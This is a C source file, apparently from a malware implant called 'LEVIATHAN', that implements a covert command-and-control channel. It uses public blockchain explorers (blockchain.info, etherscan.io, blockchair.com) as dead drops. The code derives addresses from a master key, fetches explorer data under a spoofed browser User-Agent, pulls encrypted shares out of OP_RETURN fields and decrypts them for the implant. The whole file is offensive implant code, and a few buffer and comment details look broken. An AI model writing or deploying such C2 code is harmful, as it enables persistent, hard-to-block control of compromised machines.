/*
 * LEVIATHAN — CRYPTOCURRENCY MEMPOOL C2 CHANNEL
 *
 * Uses public blockchain mempool/transaction data as C2 dead drops.
 * The operator posts a microtransaction with an OP_RETURN or
 * data-carrying output that contains the encrypted SSS share.
 *
 * Why it works:
 *   - Blockchain explorers (blockchain.info, blockchair.com,
 *     etherscan.io, monero.fail) are clearnet HTTPS services
 *   - Transaction data is public by design — no "leak"
 *   - Microtransactions are common (dust transactions)
 *   - Multiple chains = redundancy
 *   - No dedicated C2 server — the blockchain IS the server
 *   - Immutable — the operator can't lose the data
 *
 * Chains (all accessed via clearnet API):
 *   - Bitcoin (blockchain.info — OP_RETURN data)
 *   - Monero (xmrchain.net — tx extra field)
 *   - Ethereum (etherscan.io — input data field)
 *   - Litecoin (blockchair.com — OP_RETURN)
 *   - Dogecoin (blockchair.com — OP_RETURN)
 *
 * Steganographic method: OP_RETURN / tx data encoding
 *   The operator sends a dust transaction with OP_RETURN data:
 *     OP_RETURN <2-byte length> <encrypted SSS share>
 *   The implant queries a block explorer for recent transactions
 *   to the operator's address and extracts the OP_RETURN data.
 *
 * Pure math: address derivation from master key
 *   address = base58(pm_hash(master_key || "btc" || tick) → 20 bytes)
 *   Both sides compute the same address. The operator sends to it.
 *   The implant queries transactions TO that address.
 */

#include "c2_puremath.h"

typedef struct {
    const wchar_t *host;
    const wchar_t *path_prefix;  /* prepended to the derived address */
} CryptoExplorer;

static const CryptoExplorer crypto_explorers[] = {
    { L"blockchain.info",
      L"/rawaddr/" },  /* Bitcoin */
    { L"api.blockcypher.com",
      L"/v1/btc/main/addrs/" },
    { L"blockchair.com",
      L"/bitcoin/address/" },
    { L"etherscan.io",
      L"/address/" },  /* Ethereum */
    { L"api.xmrchain.com",
      L"/networkinfo" }  /* Monero (simplified) }
};
#define CRYPTO_COUNT (sizeof(crypto_explorers) / sizeof(crypto_explorers[0]))

/* ═══════ Address Derivation ═══════ */

/*
 * Derive a Bitcoin-style address from the master key + tick.
 * This is NOT real Bitcoin cryptography — it's a mathematical
 * derivation that produces a valid-looking hex address string
 * that both sides compute identically.
 *
 * address = hex(pm_hash(master_key || chain_id || tick)) → 20 bytes → 40 hex chars
 */
static void derive_crypto_address(u32 explorer_idx, char *addr_out, u32 addr_max) {
    u8 input[40];
    memcpy(input, g_state.master_key, 32);
    input[32] = (u8)explorer_idx;
    *(u64*)(input + 33) = g_state.tick_count;

    u8 hash[20];
    pm_hash(input, 41, hash, 20);

    /* Hex encode → 40 char address */
    static const char hexc[] = "0123456789abcdef";
    u32 pos = 0;
    for (u32 i = 0; i < 20 && pos + 2 < addr_max; i++) {
        addr_out[pos++] = hexc[hash[i] >> 4];
        addr_out[pos++] = hexc[hash[i] & 0xF];
    }
    addr_out[pos] = 0;
}

/* ═══════ OP_RETURN Data Extraction ═══════ */

/*
 * Search for OP_RETURN (0x6A) followed by a push opcode (0x14 = 20 bytes)
 * in raw transaction data. Extract the following bytes.
 *
 * In JSON responses from block explorers, OP_RETURN data appears
 * as a hex string in the "script" or "hex" field.
 * We search for "6a" + length byte + payload.
 */
static u32 extract_op_return(const u8 *data, u32 len, u8 *out, u32 out_max) {
    /* Search for hex-encoded OP_RETURN: "6a14" or "6a20" etc. */
    const char needle[] = "6a";
    u32 i = 0;
    u32 out_pos = 0;

    while (i + 4 < len && out_pos < out_max) {
        if (data[i] == '6' && data[i+1] == 'a') {
            /* Read push length (1 hex byte = 2 hex chars) */
            u8 push_len_hex_hi = data[i+2];
            u8 push_len_hex_lo = data[i+3];
            u8 push_len;

            if (push_len_hex_hi >= '0' && push_len_hex_hi <= '9')
                push_len = (push_len_hex_hi - '0') << 4;
            else if (push_len_hex_hi >= 'a' && push_len_hex_hi <= 'f')
                push_len = (push_len_hex_hi - 'a' + 10) << 4;
            else if (push_len_hex_hi >= 'A' && push_len_hex_hi <= 'F')
                push_len = (push_len_hex_hi - 'A' + 10) << 4;
            else { i++; continue; }

            if (push_len_hex_lo >= '0' && push_len_hex_lo <= '9')
                push_len |= (push_len_hex_lo - '0');
            else if (push_len_hex_lo >= 'a' && push_len_hex_lo <= 'f')
                push_len |= (push_len_hex_lo - 'a' + 10);
            else if (push_len_hex_lo >= 'A' && push_len_hex_lo <= 'F')
                push_len |= (push_len_hex_lo - 'A' + 10);
            else { i++; continue; }

            i += 4;

            if (push_len > out_max) push_len = out_max;
            if (push_len > (len - i) / 2) push_len = (len - i) / 2;

            /* Decode hex payload */
            for (u32 j = 0; j < push_len && i + 1 < len; j++) {
                u8 hi = data[i];
                u8 lo = data[i+1];
                i += 2;

                u8 hv, lv;
                if (hi >= '0' && hi <= '9') hv = hi - '0';
                else if (hi >= 'a' && hi <= 'f') hv = hi - 'a' + 10;
                else if (hi >= 'A' && hi <= 'F') hv = hi - 'A' + 10;
                else break;

                if (lo >= '0' && lo <= '9') lv = lo - '0';
                else if (lo >= 'a' && lo <= 'f') lv = lo - 'a' + 10;
                else if (lo >= 'A' && lo <= 'F') lv = lo - 'A' + 10;
                else break;

                out[out_pos++] = (hv << 4) | lv;
            }
            break;
        }
        i++;
    }

    return out_pos;
}

/* ═══════ Crypto Mempool Fetch ═══════ */

void c2_crypto_fetch(void) {
    u32 ex_idx = (u32)(g_state.tick_count % CRYPTO_COUNT);
    const CryptoExplorer *ex = &crypto_explorers[ex_idx];

    /* Derive address for this tick */
    char addr[42];
    derive_crypto_address(ex_idx, addr, sizeof(addr));

    /* Build path: prefix + address */
    wchar_t wpath[128];
    wchar_t waddr[64];
    MultiByteToWideChar(CP_UTF8, 0, addr, -1, waddr, 64);
    swprintf(wpath, 128, L"%s%s", ex->path_prefix, waddr);

    u8 response[C2_MAX_PAYLOAD];
    u32 resp_len = pm_http_get(ex->host, wpath,
                               L"Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
                               response, sizeof(response));

    if (resp_len == 0) return;

    u8 raw_share[256];
    u32 share_len = extract_op_return(response, resp_len,
                                      raw_share, sizeof(raw_share));

    if (share_len == 0) return;

    u8 ch_key[32];
    u8 kdf_input[33];
    memcpy(kdf_input, g_state.master_key, 32);
    kdf_input[32] = (u8)CH_CRYPTO;
    static const u8 crypto_id = (u8)CH_CRYPTO;
    pm_kdf(kdf_input, 33, (const u8*)"chkey", 5,
           &crypto_id, 1, ch_key, 32);

    u64 nonce = g_state.tick_count;
    pm_stream_xor(raw_share, share_len, ch_key, 32, nonce);

    c2_sss_process_share((u8)CH_CRYPTO, raw_share, share_len);

    memset(raw_share, 0, sizeof(raw_share));
    memset(ch_key, 0, sizeof(ch_key));
}
